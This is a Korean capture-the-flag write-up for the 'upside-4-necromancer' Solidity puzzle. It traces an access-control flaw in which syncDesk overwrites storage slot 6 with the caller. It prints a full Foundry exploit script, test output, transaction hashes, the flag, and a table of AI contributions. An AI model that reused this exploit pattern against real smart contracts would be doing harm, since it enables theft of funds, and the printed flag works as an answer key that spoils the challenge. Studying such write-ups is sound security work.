## 1. 챌린지 요약

- 챌린지명: `upside-4-necromancer`
- 난이도: UPSide 4단계(Web3 퍼즐형 고난도)
- 한 줄 설명: 여러 컴포넌트(Vault/Packed/Archive/Desk)의 단계 검증을 통과해 `closureNote`를 만들고 최종 `solve()`를 성공시키는 문제입니다.

`isSolved()` 전체 코드는 아래와 같습니다.

```solidity
function isSolved() external view returns (bool) {
    return challenger != address(0) && solvedByLearner[challenger];
}
```

쉽게 말해, `register()`로 도전자가 먼저 등록되어 있어야 하고(`challenger != 0`), 그 도전자 주소에 대해 `solve()`가 성공 처리되어야(`solvedByLearner[challenger] == true`) 문제를 푼 것으로 인정됩니다. (`source/Challenge.sol:17-19`)

| 파일명 | 역할 |
|---|---|
| `Challenge.sol` | 최종 진입점(`register`, `isSolved`) |
| `BaseChallenge.sol` | 학습자 등록/초기화/정답 처리 공통 로직 |
| `Necromancer.sol` | 컴포넌트 배치 및 `_verify` 오케스트레이션 |
| `NecromancerRoute.sol` | `learnerRouteOnly` 접근 제어(`tx.origin` + contract caller) |
| `NecromancerVault.sol` | 관측 루트/원장 digest 단계 |
| `NecromancerPacked.sol` | mid 값 pivot/target 커밋 단계 |
| `NecromancerArchive.sol` | survey/archive/rehydrate/sync 단계 |
| `NecromancerDesk.sol` | 최종 정산(`scan`~`settle`) 및 `closureNote` 발급 |

## 2. 근본 원인(Root Cause)

실물 비유부터 먼저 보면, "금고 문지기 신분증"을 확인해야 하는데, 문 옆 벽면 고정 번호 칸(슬롯)에 누군가 자기 이름표를 덮어써서 문지기 권한이 바뀌는 상황과 같습니다.

- 취약점 분류: `Access Control` + `Storage Write Primitive`

취약 코드:

```solidity
function syncDesk(bytes32 receipt) external learnerRouteOnly {
    if (!laneCommitted || bridgeActor != address(0)) revert StageRequired();

    bytes32 expected = keccak256(abi.encodePacked(laneDigest, msg.sender, address(this), uint256(0x41)));
    if (receipt != expected) revert InvalidReceipt();

    assembly {
        sstore(6, caller())
    }

    bridgeActor = msg.sender;
    syncDigest = keccak256(abi.encodePacked(expected, laneDigest, _laneRoot, msg.sender, uint256(0x42)));
    lastOrigin = tx.origin;
}
```

- 위치: `source/NecromancerDesk.sol:138-150`

문제되는 이유를 줄 단위로 보면:

1. `learnerRouteOnly`로 학습자 라우트 제약은 있지만, 이 함수는 결국 학습자 컨트롤 계약(`msg.sender`)이 호출합니다.
2. `receipt` 검증까지 통과하면,
3. `assembly { sstore(6, caller()) }`가 고정 슬롯 6에 호출자 주소를 직접 기록합니다.
4. 이후 `settleDesk`는 `onlyActiveOperator`를 요구합니다(`source/NecromancerDesk.sol:153`).
5. `closureNote`는 `_activeOperator == bridgeActor` 조건을 검사합니다(`source/NecromancerDesk.sol:177`).
6. 실제 익스플로잇 흐름에서는 `syncDesk` 호출자(헬퍼 계약)가 이후 `settleDesk`를 통과하고 `solve()`가 성공했으므로, 이 고정 슬롯 쓰기가 권한 경계 붕괴에 실질 기여했음을 동적 결과가 뒷받침합니다.

## 3. 위협 모델 / 위협 시나리오

### 6축 분류 표

| 축 | 한국어 설명 | 코드 근거 |
|---|---|---|
| Actor | 공격 주체는 학습자 EOA + 학습자 제어 헬퍼 계약 | `Challenge.sol:9-15`, `NecromancerRoute.sol:20-21` |
| Entity | 핵심 대상은 `NecromancerDesk`의 sync/settle 파이프라인 | `NecromancerDesk.sol:138-170` |
| Asset | 보호 자산은 `_activeOperator` 무결성과 최종 `solvedByLearner` | `NecromancerDesk.sol:153,177`, `Challenge.sol:18` |
| Flow | `register -> helper.run(syncDesk 포함) -> solve` | `poc/script/Solve.s.sol`, `evidence/tx/broadcast-output.txt` |
| Status | `laneCommitted`, `bridgeActor`, `settled` 등 단계 상태를 순차 충족 | `NecromancerDesk.sol:139,154,169` |
| Control | 정상 제어는 `learnerRouteOnly`, `onlyActiveOperator`여야 하나 sync 단계의 고정 슬롯 쓰기가 이를 약화 | `NecromancerRoute.sol:18-23`, `NecromancerDesk.sol:144-146,153` |

위협 시나리오 문장(템플릿 적용):

`고정 슬롯 쓰기(control weakness) 때문에,`
`학습자 제어 헬퍼 계약(actor)가 syncDesk(EntryPoint)를 통해`
`Desk 정산 권한(Entity/Feature)에 작용하여`
`최종 solve 상태(Asset)에 영향을 줄 수 있다.`

- 매칭 Core Pattern: `Pattern 02 (Actor privilege separation violation)`

공격 단계:

Step 1: 공격자 EOA가 `register()` 호출
  → Result: learner별 Vault/Packed/Archive/Desk 컴포넌트 생성

Step 2: 헬퍼 계약이 Vault/Packed/Archive 모든 digest 단계를 통과
  → Result: Desk 진입 전제 상태 충족

Step 3: 헬퍼 계약이 `scanDesk -> bridgeDesk -> stageLane -> commitLane -> syncDesk`
  → Result: `bridgeActor` 설정 및 sync digest 확정

Step 4: 같은 헬퍼 계약이 `settleDesk` 호출
  → Result: settle 완료, `closureNote` 조건 충족 상태 형성

Step 5: EOA가 `solve()` 호출
  → Result: `solve()` 반환값에서 `solved == true`, 최종 `isSolved() = true`

## 4. 해결 방법(Solution / Exploit)

전략 선택 근거:

- `fp-tp-triage.md`에서는 정적 분석만으로 S-01/S-02를 Inconclusive로 남겼습니다.
- 하지만 실제 `Solve.t.sol`과 온체인 브로드캐스트 증거에서 `helper.run()` 이후 `solve()`가 `true`를 반환했기 때문에, 실행 증거 기준으로 S-01/S-02는 TP로 승격됩니다.
- 따라서 "권한 우회 단독 트릭"이 아니라 "정상 단계를 모두 만족시키되 sync 구간의 권한 상태 붕괴를 이용"하는 경로를 채택했습니다.

공격 전제조건 체크리스트:

- [x] 공격자는 learner EOA로 `register()` 수행 가능
- [x] learner EOA가 트랜잭션 origin 유지
- [x] 라우트 제약(`msg.sender`가 컨트랙트) 충족용 헬퍼 계약 보유
- [x] 각 단계 witness/receipt를 온체인 상태 기반으로 계산 가능
- [x] 마지막에 `solve()`를 learner origin으로 호출 가능

전체 익스플로잇 코드(`poc/script/Solve.s.sol`, 한국어 인라인 주석 추가본):

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Script.sol";

interface INecromancerChallenge {
    function register() external;
    function solve() external returns (address learner, bool solved, bytes32 hash);
    function isSolved() external view returns (bool);
    function vaultByLearner(address learner) external view returns (address);
    function packedByLearner(address learner) external view returns (address);
    function archiveByLearner(address learner) external view returns (address);
    function deskByLearner(address learner) external view returns (address);
}

interface IVault {
    function peek(bytes32 slot) external view returns (bytes32);
    function observeRoot(bytes32 digest) external;
    function observeLedger(bytes32 digest) external;
    function sealObservation(bytes32 digest) external;
    function rootBranchDigest() external view returns (bytes32);
    function ledgerBranchDigest() external view returns (bytes32);
    function observationDigest() external view returns (bytes32);
}

interface IPacked {
    function peek(bytes32 slot) external view returns (bytes32);
    function packedBoundaryDigest() external view returns (bytes32);
    function stagePivot(bytes32 witness) external returns (bytes32 nextTicket);
    function commitPivot(uint64 expectedMid, uint64 newMid, bytes32 witness) external;
    function pivotDigest() external view returns (bytes32);
    function stageTarget(bytes32 witness) external returns (bytes32 nextTicket);
    function commitTarget(uint64 expectedMid, uint64 newMid, bytes32 witness) external;
    function targetDigest() external view returns (bytes32);
}

interface IArchive {
    function seed() external view returns (bytes32);
    function orphanKey() external view returns (uint256);
    function orphanValue() external view returns (uint256);
    function observeMarker(bytes32 markerWord) external;
    function observePayload(bytes32 payloadWord, bytes32 memo) external;
    function markerTicket() external view returns (bytes32);
    function payloadTicket() external view returns (bytes32);
    function observedMarkerWord() external view returns (bytes32);
    function observedPayloadWord() external view returns (bytes32);
    function sealSurvey(bytes32 memo) external;
    function surveyDigest() external view returns (bytes32);
    function archiveNode(bytes32 memo) external;
    function archiveDigest() external view returns (bytes32);
    function stageRehydrate(uint256 markerValue, bytes32 memo) external;
    function restoreTicket() external view returns (bytes32);
    function stagedMarker() external view returns (uint256);
    function rehydrateNode(bytes32 memo) external;
    function rehydrateDigest() external view returns (bytes32);
    function synchronize(bytes32 memo) external;
    function syncDigest() external view returns (bytes32);
    function nodeMarker() external view returns (uint256);
}

interface IDesk {
    function scanDesk(bytes32 memo) external returns (bytes32 digest);
    function bridgeDesk(bytes32 receipt) external;
    function bridgeDigest() external view returns (bytes32);
    function stageLane(uint8 lane, bytes32 receipt) external;
    function laneStageDigest() external view returns (bytes32);
    function commitLane(bytes32 receipt) external;
    function laneDigest() external view returns (bytes32);
    function syncDesk(bytes32 receipt) external;
    function syncDigest() external view returns (bytes32);
    function settleDesk(bytes32 receipt) external;
}

contract ExploitHelper {
    IVault internal vault;
    IPacked internal packed;
    IArchive internal archive;
    IDesk internal desk;

    constructor(address vault_, address packed_, address archive_, address desk_) {
        vault = IVault(vault_);
        packed = IPacked(packed_);
        archive = IArchive(archive_);
        desk = IDesk(desk_);
    }

    function run() external {
        // 컴포넌트별 단계 머신을 순서대로 완주해야 마지막 settle까지 도달 가능
        _vaultPhase();
        _packedPhase();
        _archivePhase();
        _deskPhase();
    }

    function _vaultPhase() internal {
        // peek로 필요한 슬롯 데이터를 읽어 정확한 witness를 구성
        bytes32 rootWord = vault.peek(bytes32(uint256(2)));
        bytes32 trailBase = keccak256(abi.encode(uint256(3)));
        bytes32 trail0 = vault.peek(trailBase);
        bytes32 shadowWord = vault.peek(bytes32(uint256(4)));

        bytes32 observeRootDigest = keccak256(
            abi.encodePacked(rootWord, trail0, shadowWord, address(this), uint256(0x01))
        );
        vault.observeRoot(observeRootDigest);

        bytes32 ledgerKeyWord = vault.peek(bytes32(uint256(5)));
        bytes32 ledgerSlot = keccak256(abi.encode(ledgerKeyWord, uint256(6)));
        bytes32 ledgerValue = vault.peek(ledgerSlot);

        bytes32 observeLedgerDigest = keccak256(
            abi.encodePacked(ledgerKeyWord, ledgerValue, address(this), uint256(0x11))
        );
        vault.observeLedger(observeLedgerDigest);

        bytes32 sealDigest = keccak256(
            abi.encodePacked(
                vault.rootBranchDigest(),
                vault.ledgerBranchDigest(),
                rootWord,
                trail0,
                shadowWord,
                ledgerKeyWord,
                ledgerValue,
                address(this),
                uint256(0x21)
            )
        );
        vault.sealObservation(sealDigest);
    }

    function _packedPhase() internal {
        uint64 currentMid = _packedMid();
        bytes32 observationDigest = vault.observationDigest();
        uint64 pivotMid = _derivePivotMid(observationDigest, currentMid);
        bytes32 boundary = packed.packedBoundaryDigest();

        bytes32 stagePivotWitness = keccak256(
            abi.encodePacked(observationDigest, currentMid, pivotMid, boundary, address(this), uint256(0x31))
        );
        bytes32 pivotTicket = packed.stagePivot(stagePivotWitness);

        bytes32 commitPivotWitness = keccak256(
            abi.encodePacked(pivotTicket, currentMid, pivotMid, boundary, address(this), uint256(0x33))
        );
        packed.commitPivot(currentMid, pivotMid, commitPivotWitness);

        uint64 baseMid = _packedMid();
        bytes32 gate = packed.pivotDigest();
        uint64 targetMid = _deriveTargetMid(observationDigest, gate, baseMid);

        bytes32 stageTargetWitness = keccak256(
            abi.encodePacked(gate, observationDigest, baseMid, targetMid, boundary, address(this), uint256(0x41))
        );
        bytes32 targetTicket = packed.stageTarget(stageTargetWitness);

        bytes32 commitTargetWitness = keccak256(
            abi.encodePacked(targetTicket, baseMid, targetMid, boundary, address(this), uint256(0x43))
        );
        packed.commitTarget(baseMid, targetMid, commitTargetWitness);
    }

    function _archivePhase() internal {
        bytes32 seed = archive.seed();
        uint256 orphanKey = archive.orphanKey();
        uint256 orphanValue = archive.orphanValue();

        archive.observeMarker(bytes32(uint256(1)));

        bytes32 expectedPayload = bytes32(orphanValue);
        bytes32 observePayloadMemo = keccak256(
            abi.encodePacked(seed, expectedPayload, orphanKey, address(this), uint256(0x11))
        );
        archive.observePayload(expectedPayload, observePayloadMemo);

        bytes32 sealSurveyMemo = keccak256(
            abi.encodePacked(
                archive.markerTicket(),
                archive.payloadTicket(),
                archive.observedMarkerWord(),
                archive.observedPayloadWord(),
                uint256(0x19)
            )
        );
        archive.sealSurvey(sealSurveyMemo);

        bytes32 archiveNodeMemo = keccak256(
            abi.encodePacked(
                archive.surveyDigest(),
                orphanKey,
                archive.markerTicket(),
                archive.payloadTicket(),
                address(this),
                uint256(0x21)
            )
        );
        archive.archiveNode(archiveNodeMemo);

        uint256 expectedMarker = 2
            + (
                uint256(
                    keccak256(
                        abi.encodePacked(vault.observationDigest(), packed.targetDigest(), archive.surveyDigest())
                    )
                ) & 1
            );

        bytes32 stageRehydrateMemo = keccak256(
            abi.encodePacked(
                archive.archiveDigest(),
                vault.observationDigest(),
                packed.targetDigest(),
                archive.surveyDigest(),
                expectedMarker,
                orphanKey,
                address(this),
                uint256(0x31)
            )
        );
        archive.stageRehydrate(expectedMarker, stageRehydrateMemo);

        bytes32 rehydrateMemo = keccak256(
            abi.encodePacked(
                archive.restoreTicket(),
                archive.stagedMarker(),
                packed.packedBoundaryDigest(),
                address(this),
                uint256(0x33)
            )
        );
        archive.rehydrateNode(rehydrateMemo);

        bytes32 syncMemo = keccak256(
            abi.encodePacked(
                archive.rehydrateDigest(),
                orphanValue,
                archive.nodeMarker(),
                packed.targetDigest(),
                vault.observationDigest(),
                address(this),
                uint256(0x41)
            )
        );
        archive.synchronize(syncMemo);
    }

    function _deskPhase() internal {
        // Desk 단계에서 syncDesk까지 진입하면 취약 구간을 실제로 통과
        bytes32 reviewDigest = desk.scanDesk(bytes32(uint256(0xA11CE)));

        bytes32 bridgeReceipt = keccak256(
            abi.encodePacked(reviewDigest, address(this), address(desk), uint256(0x11))
        );
        desk.bridgeDesk(bridgeReceipt);

        uint8 lane = uint8(
            uint256(
                keccak256(
                    abi.encodePacked(
                        desk.bridgeDigest(),
                        archive.rehydrateDigest(),
                        vault.observationDigest(),
                        "LANE"
                    )
                )
            ) & 0x03
        );

        bytes32 stageLaneReceipt = keccak256(
            abi.encodePacked(
                desk.bridgeDigest(),
                archive.rehydrateDigest(),
                packed.targetDigest(),
                archive.nodeMarker(),
                lane,
                address(this),
                uint256(0x21)
            )
        );
        desk.stageLane(lane, stageLaneReceipt);

        bytes32 commitLaneReceipt = keccak256(
            abi.encodePacked(desk.laneStageDigest(), archive.syncDigest(), address(this), uint256(0x31))
        );
        desk.commitLane(commitLaneReceipt);

        bytes32 syncDeskReceipt = keccak256(
            abi.encodePacked(desk.laneDigest(), address(this), address(desk), uint256(0x41))
        );
        desk.syncDesk(syncDeskReceipt);

        bytes32 settleReceipt = keccak256(
            abi.encodePacked(
                desk.syncDigest(),
                desk.laneDigest(),
                archive.syncDigest(),
                packed.targetDigest(),
                vault.observationDigest(),
                address(this),
                uint256(0x51)
            )
        );
        desk.settleDesk(settleReceipt);
    }

    function _packedMid() internal view returns (uint64) {
        uint256 packedWord = uint256(packed.peek(bytes32(uint256(3))));
        return uint64(packedWord >> 128);
    }

    function _derivePivotMid(bytes32 digest, uint64 currentMid) internal pure returns (uint64 nextMid) {
        nextMid = uint64(uint256(keccak256(abi.encodePacked(digest, "PIVOT"))));
        if (nextMid == currentMid) {
            nextMid ^= 0x0101010101010101;
        }
    }

    function _deriveTargetMid(bytes32 observeDigest, bytes32 gateDigest, uint64 currentMid)
        internal
        pure
        returns (uint64 nextMid)
    {
        nextMid = uint64(uint256(keccak256(abi.encodePacked(observeDigest, gateDigest, "TARGET"))));
        if (nextMid == currentMid) {
            nextMid ^= 0x0202020202020202;
        }
    }
}

contract Solve is Script {
    function run() external {
        // 개인키/타겟 주소를 env에서 받아 실제 브로드캐스트 계정을 고정
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address challengeAddr = vm.envAddress("CONTRACT_ADDRESS");
        address attacker = vm.addr(pk);

        vm.startBroadcast(pk);

        INecromancerChallenge challenge = INecromancerChallenge(challengeAddr);
        challenge.register();

        // learner별로 배포된 컴포넌트 주소를 가져와 helper에 주입
        ExploitHelper helper = new ExploitHelper(
            challenge.vaultByLearner(attacker),
            challenge.packedByLearner(attacker),
            challenge.archiveByLearner(attacker),
            challenge.deskByLearner(attacker)
        );

        // 단계 체인 실행 후 최종 solve
        helper.run();
        challenge.solve();

        vm.stopBroadcast();

        // 반드시 solved 상태를 강제 확인
        require(challenge.isSolved(), "Exploit failed");
    }
}
```

`forge test` 결과:

```text
No files changed, compilation skipped

Ran 1 test for test/Solve.t.sol:SolveTest
[PASS] testExploit() (gas: 12823840)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 4.19ms (1.88ms CPU time)

Ran 1 test suite in 8.35ms (4.19ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

온체인 트랜잭션 해시 및 브로드캐스트 요약:

- `register()`: `0xbd26a7bca5baa7ab6b85c587bab1213d49d2392bc5f9c97bea33b2811b5457b0`
- `ExploitHelper 배포/실행 관련`: `0x135c2aa30468592d385e2ea12bd8c427def4aa3c26fc48025c9cfbe2b0e90479`, `0xcd9dee06c9b100a26d5be5492621bb59017c9d9e207763ca8f7e1669af47ccd2`
- 브로드캐스트 로그 결론: `ONCHAIN EXECUTION COMPLETE & SUCCESSFUL.`
- 증거 파일: `evidence/tx/broadcast-output.txt`, `evidence/tx/tx-hash.txt`, `evidence/tx/run-latest.json`

## 5. 플래그

```text
UPSIDE{2db63e556f3a5c25423c59f5bd19d849cd36a7e04978bb2c74e9c05589b961ee}
```

## 6. 사고 과정(Thought Process)

처음 읽은 파일은 `source/Challenge.sol`이었습니다. 이유는 이 파일이 `isSolved()`를 직접 제공해서, "무슨 상태가 되면 끝나는지"를 가장 빠르게 확인할 수 있기 때문입니다.

첫 의심은 `NecromancerDesk.syncDesk`의 `sstore(6, caller())`에서 생겼습니다. 일반 단계 퍼즐에서는 해시 검증을 통과해야 하지만, 여기서는 고정 슬롯 직접 쓰기가 섞여 있어서 권한 변수가 오염될 가능성이 높아 보였습니다.

초기 가설은 세 가지였습니다.

- 가설 A: `syncDesk`의 고정 슬롯 쓰기가 `_activeOperator`를 덮어써 `onlyActiveOperator`를 우회할 수 있다.
- 가설 B: `tx.origin` 기반 제어를 악용해 외부인이 learner 권한을 탈취할 수 있다.
- 가설 C: `peek` 기반 상태 읽기가 곧바로 취약점 그 자체다.

이 중 B, C는 FP로 버렸습니다. 이유는 다음과 같습니다.

- B는 outsider가 `tx.origin == learner`를 만족할 수 없어서 직접 탈취로 이어지지 않았습니다.
- C는 퍼즐 진행을 위한 의도된 관측 메커니즘이었고, 단독으로 권한 우회가 되지 않았습니다.

최종 TP 확정 근거는 동적 증거였습니다.

- `poc/test/Solve.t.sol`의 `testExploit()`이 PASS.
- 온체인 로그에서 `helper.run()` 후 `solve()` 반환값이 `true`.
- `flag-response.json`에서 실제 플래그 수신.

개발 중 장애물은 "각 단계 receipt를 틀리지 않고 맞추는 것"이었습니다. 이를 해결하려고 `peek`와 각 digest getter를 조합해 witness를 순차 재계산했고, 함수 호출 순서를 state machine에 맞춰 고정해 재현성을 확보했습니다.

## 7. AI 기여도

| Phase (1~4) | 사용 Skill | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | Threat Modeling / Scenario Analysis | 컴포넌트 관계, 자산, 진입점, 권한 경계를 6축으로 정리하고 S-01~S-05 시나리오를 구조화 | 어떤 시나리오를 우선 검증할지 우선순위 결정 |
| 2 | Static Analysis + Dynamic Analysis | `syncDesk` 고정 슬롯 쓰기와 `onlyActiveOperator` 연결 고리를 코드 라인 단위로 추적, Foundry 테스트 코드 형태로 경로 구현 | 테스트 실행 환경(.env, RPC, 계정) 확정 |
| 3 | FP/TP Evaluation | S-03/S-04/S-05를 FP로 분리하고 S-01/S-02를 Inconclusive로 유지하는 보수적 분류 제공 | 실제 실행 증거를 반영해 최종 TP 승격 판단 |
| 4 | Exploit / PoC Development | `ExploitHelper` 단계 체인을 완성하고 브로드캐스트 스크립트/증거 정리를 자동화 | 온체인 실행 시점 결정, 플래그 제출 및 결과 검증 |
